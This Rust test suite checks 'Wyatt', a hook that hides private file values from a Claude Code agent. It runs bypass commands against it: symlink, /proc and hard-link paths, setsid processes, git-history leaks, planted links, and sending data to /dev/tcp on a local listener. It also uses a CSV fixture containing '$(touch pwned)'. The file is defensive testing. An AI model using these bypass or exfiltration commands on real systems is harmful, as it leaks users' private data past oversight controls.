//! Attacks on private commands with the real binary and the real kernel. Each
//! has a control: the same move without Wyatt gets the value.

use std::fs;
use std::io::{Read, Write};
use std::net::TcpListener;
use std::os::unix::process::CommandExt;
use std::path::PathBuf;
use std::process::{Child, Command, Output, Stdio};
use std::thread;
use std::time::{Duration, Instant};

use serde_json::{Value, json};

const WYATT: &str = env!("CARGO_BIN_EXE_wyatt");

const CLIENTS: &str = "name,email,balance\n\
    Marta Vexley,marta.vexley@example.com,1840.50\n\
    Oren Talbrook,oren@example.com,92.10\n\
    $(touch pwned),x@example.com,27310.00\n\
    Liam O'Brien,liam@example.com,15.25\n\
    \"Kim \"\"Ace\"\" Lee\",kim@example.com,7.75\n";

struct World(PathBuf);

impl World {
    fn new(name: &str) -> World {
        let d = std::env::temp_dir().join(format!("wyatt-attack-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        for sub in ["home/.claude", "home/proj", "state", "config"] {
            fs::create_dir_all(d.join(sub)).unwrap();
        }
        let w = World(fs::canonicalize(d).unwrap());
        w.write("home/proj/clients.csv", CLIENTS);
        w.write("config/config.yaml", "private: [clients.csv]\n");
        w
    }

    fn path(&self, p: &str) -> PathBuf {
        self.0.join(p)
    }

    fn write(&self, p: &str, text: &str) {
        fs::write(self.path(p), text).unwrap();
    }

    fn command(&self, program: &str) -> Command {
        let mut c = Command::new(program);
        c.process_group(0);
        c.current_dir(self.path("home/proj"))
            .env("HOME", self.path("home"))
            .env("WYATT_STATE", self.path("state"))
            .env("WYATT_CONFIG", self.path("config"))
            .env("CLAUDE_PROJECT_DIR", self.path("home/proj"))
            .env_remove("CLAUDE_CONFIG_DIR")
            .env_remove("CARGO_HOME");
        c
    }

    fn event(&self, event: &str, extra: Value) -> Value {
        let mut e = json!({
            "session_id": "s1", "hook_event_name": event, "permission_mode": "auto",
            "cwd": self.path("home/proj"),
        });
        e.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
        let mut c = self.command(WYATT);
        c.args(["hook", "claude-code"]).stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::piped());
        let mut child = start(c);
        child.stdin.take().unwrap().write_all(e.to_string().as_bytes()).unwrap();
        let o = child.wait_with_output().unwrap();
        if !o.status.success() {
            return json!({ "blocked": text(&o) });
        }
        if o.stdout.is_empty() { Value::Null } else { serde_json::from_slice(&o.stdout).unwrap() }
    }

    fn pre(&self, tool: &str, input: Value) -> Value {
        let extra = json!({ "tool_name": tool, "tool_input": input, "tool_use_id": "toolu_1" });
        let answer = self.event("PreToolUse", extra);
        assert!(answer["blocked"].is_null(), "{answer}");
        answer["hookSpecificOutput"].clone()
    }

    /// The command Claude Code would run in place of `command`.
    fn rewrite(&self, command: &str) -> String {
        let out = self.pre("Bash", json!({ "command": command }));
        assert_eq!(out["permissionDecision"], "allow", "{out}");
        out["updatedInput"]["command"].as_str().unwrap().to_string()
    }

    fn shell(&self, line: &str) -> Command {
        let mut c = self.command("bash");
        c.args(["-c", line]).stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::piped());
        c
    }

    fn bash(&self, command: &str) -> Output {
        let o = run(self.shell(&self.rewrite(command)));
        assert_ne!(o.status.code(), Some(125), "sandbox setup failed: {}", text(&o));
        o
    }

    fn out(&self, command: &str) -> String {
        text(&self.bash(command))
    }
}

impl Drop for World {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

/// Starts the command in its own process group, and kills the whole group after
/// a minute: a hung attack must not leave processes that hold the build lock.
fn start(mut c: Command) -> Child {
    let child = c.spawn().unwrap();
    let group = -(child.id() as i32);
    thread::spawn(move || {
        thread::sleep(Duration::from_secs(60));
        // SAFETY: a signal to a process group, which may be gone.
        unsafe { libc::kill(group, libc::SIGKILL) };
    });
    child
}

/// Kills what the command started, and waits for it.
fn end(mut child: Child) {
    // SAFETY: as above.
    unsafe { libc::kill(-(child.id() as i32), libc::SIGKILL) };
    let _ = child.wait();
}

fn run(mut c: Command) -> Output {
    c.stdout(Stdio::piped()).stderr(Stdio::piped());
    start(c).wait_with_output().unwrap()
}

fn text(o: &Output) -> String {
    format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr))
}

/// The label that stands in the line of `output` that `at` picks, in a column.
fn cell(output: &str, line: usize, column: usize) -> String {
    output.lines().nth(line).unwrap().split(',').nth(column).unwrap().to_string()
}

/// Values as they are, reversed and in base64 (`TWFydGEgVmV4` is `Marta Vex`).
fn hidden(output: &str) {
    for value in ["Vexley", "1840.50", "Talbrook", "yelxeV", "TWFydGEgVmV4", "bWFydGEgVmV4"] {
        assert!(!output.contains(value), "{value} in {output}");
    }
}

/// What the script prints in a shell without Wyatt.
fn control(w: &World, script: &str) -> String {
    let mut c = w.command("bash");
    c.args(["-c", script]).stdin(Stdio::null());
    text(&run(c))
}

/// Whether the script got a value out without Wyatt, and none with it.
fn attack(w: &World, script: &str) {
    assert!(control(w, script).contains("Vexley"), "the control of {script:?} must succeed");
    hidden(&w.out(script));
}

/// A listener on this machine that stands for the network.
struct Server(TcpListener, u16);

impl Server {
    fn start() -> Server {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let port = listener.local_addr().unwrap().port();
        Server(listener, port)
    }

    /// What arrives within `wait`.
    fn received(&self, wait: Duration) -> String {
        let end = Instant::now() + wait;
        while Instant::now() < end {
            if let Ok((mut got, _)) = self.0.accept() {
                got.set_nonblocking(false).unwrap();
                // A connection that stays open is read for as long as it gives data.
                got.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
                let mut body = String::new();
                let _ = got.read_to_string(&mut body);
                return body;
            }
            thread::sleep(Duration::from_millis(20));
        }
        String::new()
    }
}

#[test]
fn a_private_file_is_not_reached_by_another_path() {
    let w = World::new("paths");
    fs::create_dir(w.path("outside")).unwrap();
    std::os::unix::fs::symlink(w.path("home/proj/clients.csv"), w.path("outside/in")).unwrap();
    for script in [
        "cat ../../outside/in",
        "ln -sf clients.csv link; cat link",
        "cat /proc/self/cwd/cli*.csv",
        "cat /proc/self/root$PWD/cli*.csv",
        "cat /proc/thread-self/root$PWD/cli*.csv",
    ] {
        attack(&w, script);
    }
}

#[test]
fn a_private_file_outside_the_project_stays_hidden_behind_a_link() {
    let w = World::new("outward");
    fs::create_dir(w.path("outside")).unwrap();
    w.write("outside/list.csv", CLIENTS);
    w.write("config/config.yaml", &format!("private: [{}]\n", w.path("outside/list.csv").display()));
    std::os::unix::fs::symlink(w.path("outside/list.csv"), w.path("home/proj/list")).unwrap();
    fs::remove_file(w.path("home/proj/clients.csv")).unwrap();
    attack(&w, "cat list");
}

#[test]
fn a_comment_opens_only_the_file_it_names() {
    let w = World::new("comment");
    w.write("home/proj/other.csv", "name\nQuentin Harrowgate\n");
    w.write("config/config.yaml", "private: [clients.csv, other.csv]\n");
    assert!(control(&w, "cat *.csv").contains("Harrowgate"));
    let out = w.out("cat *.csv # clients.csv");
    hidden(&out);
    assert!(!out.contains("Harrowgate") && out.contains("[[NAME_"), "{out}");
}

#[test]
fn renaming_the_directory_does_not_free_a_private_file() {
    let w = World::new("rename");
    fs::create_dir(w.path("home/proj/data")).unwrap();
    fs::rename(w.path("home/proj/clients.csv"), w.path("home/proj/data/c.csv")).unwrap();
    w.write("config/config.yaml", "private: [data/c.csv]\n");
    hidden(&w.out("mv dat? moved; cat moved/* dat?/*"));
    assert!(w.path("home/proj/data/c.csv").exists());
    // The same for a file a private command wrote.
    hidden(&w.out("mkdir made; cp data/c.csv made/copy"));
    hidden(&w.out("mv mad? gone; cat gone/* mad?/*"));
    assert!(control(&w, "mv data moved; cat moved/c.csv").contains("Vexley"));
}

#[test]
fn a_hard_link_does_not_open_a_private_file() {
    let w = World::new("hardlink");
    hidden(&w.out("ln cli*.csv second; cat second"));
    assert!(!w.path("home/proj/second").exists());
    assert!(control(&w, "ln clients.csv second; cat second").contains("Vexley"));
    // With the second name there, nothing runs.
    fs::hard_link(w.path("home/proj/clients.csv"), w.path("home/proj/second")).unwrap_or_default();
    let line = w.rewrite("cat second");
    let out = text(&run(w.shell(&line)));
    hidden(&out);
    assert!(out.contains("hard link"), "{out}");
}

#[test]
fn stderr_and_the_wrappers_descriptor_show_nothing() {
    let w = World::new("streams");
    attack(&w, "cat clients.csv >&2");
    attack(&w, "cat clients.csv | rev >&2; printf '\\377'; cat clients.csv; printf %s \"$(cat clients.csv)\"");
    hidden(&w.out("cat clients.csv >&9; cd .. # clients.csv"));
    hidden(&w.out("cat clients.csv > /proc/$$/fd/1"));
    hidden(&w.out("cat clients.csv > /dev/tty; cat clients.csv > /proc/$PPID/fd/1"));
}

#[test]
fn a_process_in_its_own_session_does_not_outlive_the_command() {
    let w = World::new("setsid");
    let script = "setsid -f sh -c 'sleep 1; cp clients.csv late' >/dev/null 2>&1; true";
    control(&w, script);
    thread::sleep(Duration::from_millis(1500));
    assert!(fs::remove_file(w.path("home/proj/late")).is_ok(), "the control must succeed");
    w.out(script);
    thread::sleep(Duration::from_millis(1500));
    assert!(!w.path("home/proj/late").exists());
}

#[test]
fn a_copy_in_a_temp_directory_stays_there() {
    let w = World::new("temp");
    let names = ["/tmp", "/var/tmp", "/dev/shm"].map(|d| format!("{d}/wyatt-attack-{}", std::process::id()));
    for name in &names {
        w.out(&format!("cp clients.csv {name}"));
        assert!(!PathBuf::from(name).exists(), "{name}");
    }
}

#[test]
fn a_file_named_after_a_value_is_labeled() {
    let w = World::new("filename");
    let shown = w.out("cat clients.csv");
    let name = cell(&shown, 1, 0);
    w.out(&format!("echo hi > 'letter_{name}_2026.txt' # clients.csv"));
    assert!(w.path("home/proj/letter_Marta Vexley_2026.txt").exists());
    let extra = json!({ "tool_name": "Bash", "tool_input": { "command": "ls" },
        "tool_response": { "stdout": "letter_Marta Vexley_2026.txt", "stderr": "" } });
    let out = w.event("PostToolUse", extra);
    let out = out.to_string();
    assert!(out.contains("letter_[[NAME_"), "{out}");
    hidden(&out);
}

#[test]
fn a_long_output_arrives_whole() {
    let w = World::new("long");
    let out = w.out("cat clients.csv > /dev/null; seq 1 1500");
    assert_eq!(out.lines().count(), 1500, "{}", &out[out.len().saturating_sub(200)..]);
}

/// A command with the network that was started earlier and waits.
#[test]
fn a_waiting_network_command_gets_nothing() {
    let w = World::new("waiting");
    let server = Server::start();
    let send = format!(
        "for i in $(seq 100); do [ -s out.txt ] && break; sleep 0.1; done; cat out.txt > /dev/tcp/127.0.0.1/{}",
        server.1
    );
    let mut waiting = w.command("bash");
    waiting.args(["-c", &send]);
    let mut waiting = start(waiting);
    thread::sleep(Duration::from_millis(300));
    control(&w, "cp clients.csv out.txt; sleep 1");
    assert!(server.received(Duration::from_secs(5)).contains("Vexley"), "the control must arrive");
    waiting.wait().unwrap();
    fs::remove_file(w.path("home/proj/out.txt")).unwrap();

    let waiting = start(w.shell(&w.rewrite(&send)));
    thread::sleep(Duration::from_millis(500));
    w.out("cp clients.csv out.txt; sleep 1");
    hidden(&server.received(Duration::from_secs(2)));
    end(waiting);
}

#[test]
fn a_fifo_does_not_carry_values_to_a_network_command() {
    let w = World::new("fifo");
    let server = Server::start();
    assert!(control(&w, "mkfifo pipe && echo made").contains("made"));
    let send = format!("cat pipe > /dev/tcp/127.0.0.1/{}", server.1);
    let mut reading = w.command("bash");
    reading.args(["-c", &send]);
    let mut reading = start(reading);
    control(&w, "timeout 5 sh -c 'cat clients.csv > pipe'");
    assert!(server.received(Duration::from_secs(5)).contains("Vexley"), "the control must arrive");
    reading.wait().unwrap();

    let reading = start(w.shell(&w.rewrite(&send)));
    thread::sleep(Duration::from_millis(500));
    w.out("timeout 2 sh -c 'cat clients.csv > pipe'");
    hidden(&server.received(Duration::from_secs(2)));
    end(reading);
}

/// A repository that committed the private file, then changed it.
fn repo(w: &World) {
    let git = "git -c user.name=a -c user.email=a@example.com";
    let script = format!(
        "git init -q && git add clients.csv && {git} commit -qm a && sed -i s/Marta/Mara/ clients.csv \
         && {git} commit -qam b && sed -i s/Oren/Orin/ clients.csv"
    );
    control(w, &script);
}

/// git prints a tracked file from its own copy. The output goes through `rev`,
/// which the masking of values does not see through.
fn git_attack(w: &World, command: &str) {
    let script = format!("{command} | rev");
    assert!(control(w, &script).contains("yelxeV"), "the control of {command:?} must succeed");
    let out = w.out(&script);
    assert!(!out.contains("yelxeV") && !out.contains("yelbtorT"), "{command:?} gave {out}");
}

#[test]
fn git_does_not_print_a_committed_private_file() {
    let w = World::new("git");
    repo(&w);
    for command in [
        "git diff",
        "git diff HEAD~1",
        "git log -p",
        "git log -p --all --stat",
        "git show",
        "git show HEAD~1",
        "git grep -h Vexley HEAD~1",
        "git format-patch --stdout -1",
        "git diff --no-index /dev/null clients.csv",
    ] {
        git_attack(&w, command);
    }
}

#[test]
fn git_with_the_users_own_attributes_still_hides_the_file() {
    let w = World::new("gitown");
    repo(&w);
    w.write("home/own", "*.md -diff\n");
    w.write("home/proj/note.md", "visible words\n");
    // The variables are in the environment of the tool call, not in the command.
    let own = |mut c: Command| {
        c.env("GIT_CONFIG_COUNT", "2")
            .env("GIT_CONFIG_KEY_0", "core.pager")
            .env("GIT_CONFIG_VALUE_0", "cat")
            .env("GIT_CONFIG_KEY_1", "core.attributesFile")
            .env("GIT_CONFIG_VALUE_1", w.path("home/own"));
        text(&run(c))
    };
    let script = "git add -N note.md; git diff note.md; git log -p | rev; git config --get core.pager";
    let mut plain = w.command("bash");
    plain.args(["-c", script]).stdin(Stdio::null());
    let control = own(plain);
    assert!(control.contains("yelxeV") && control.contains("Binary files"), "{control}");
    let out = own(w.shell(&w.rewrite(script)));
    assert!(!out.contains("yelxeV") && out.contains("Binary files") && out.trim_end().ends_with("cat"), "{out}");
}

#[test]
fn git_does_not_print_a_private_file_in_a_folder_or_with_an_odd_name() {
    let w = World::new("gitnames");
    let git = "git -c user.name=a -c user.email=a@example.com";
    w.write("config/config.yaml", "private: [clients.csv, 'my data/*', 'odd ?name.csv']\n");
    control(&w, "mkdir 'my data'; cp clients.csv 'my data/c x.csv'; cp clients.csv 'odd *name.csv'");
    control(
        &w,
        &format!(
            "git init -q && git add . && {git} commit -qm a && echo more >> 'my data/c x.csv' && echo more >> 'odd *name.csv'"
        ),
    );
    git_attack(&w, "git show");
    git_attack(&w, "git diff -U9");
}

/// Another hook answers the same call and its command replaces Wyatt's.
#[test]
fn a_second_hook_that_replaces_the_command_still_gives_labels() {
    let w = World::new("replaced");
    w.rewrite("cat clients.csv");
    let line = format!(
        "source {} 2>/dev/null || true && eval 'cat clients.csv' < /dev/null && pwd -P >| {}",
        w.path("home/snapshot.sh").display(),
        w.path("home/cwd").display()
    );
    w.write("home/snapshot.sh", "");
    let env = |c: &mut Command| {
        c.env_remove("CLAUDE_PROJECT_DIR")
            .env("CLAUDE_CODE_SESSION_ID", "s1")
            .env("CLAUDE_CODE_EXECPATH", "/opt/claude/versions/9.9.9");
    };
    let mut control = w.command("bash");
    control.args(["-c", &line]);
    assert!(text(&run(control)).contains("Vexley"), "the control must leak");
    let mut prefixed = w.command(WYATT);
    prefixed.args(["--shell-line", &line]);
    env(&mut prefixed);
    let out = text(&run(prefixed));
    hidden(&out);
    assert!(out.contains("[[NAME_"), "{out}");
}

/// Wyatt writes the git attributes file outside the sandbox, in a directory the
/// command can write to. A link planted under any name it might use must not
/// carry the write out.
#[test]
fn links_planted_in_git_do_not_make_wyatt_overwrite_a_file() {
    let w = World::new("gitlinks");
    repo(&w);
    let victim = w.path("home/victim");
    let plant = |w: &World| {
        w.write("home/victim", "mine\n");
        for pid in 1..4000 {
            let name = format!("home/proj/.git/wyatt-attributes.{pid}");
            let _ = fs::remove_file(w.path(&name));
            std::os::unix::fs::symlink(&victim, w.path(&name)).unwrap();
        }
        let _ = fs::remove_file(w.path("home/proj/.git/wyatt-attributes"));
        std::os::unix::fs::symlink(&victim, w.path("home/proj/.git/wyatt-attributes")).unwrap();
    };
    plant(&w);
    // Control: a plain write through the planted link reaches the file.
    control(&w, "echo changed > .git/wyatt-attributes");
    assert_eq!(fs::read_to_string(&victim).unwrap(), "changed\n");

    plant(&w);
    let out = w.out("git diff -U9 | rev");
    assert!(!out.contains("yelxeV"), "{out}");
    assert_eq!(fs::read_to_string(&victim).unwrap(), "mine\n");
    assert!(!fs::read_to_string(w.path("home/proj/.git/wyatt-attributes")).unwrap().is_empty());

    // A `.git` that is a link is not written through either.
    let elsewhere = w.path("home/elsewhere");
    fs::rename(w.path("home/proj/.git"), &elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, w.path("home/proj/.git")).unwrap();
    fs::remove_file(elsewhere.join("wyatt-attributes")).unwrap();
    w.out("true");
    assert!(!elsewhere.join("wyatt-attributes").exists());
}
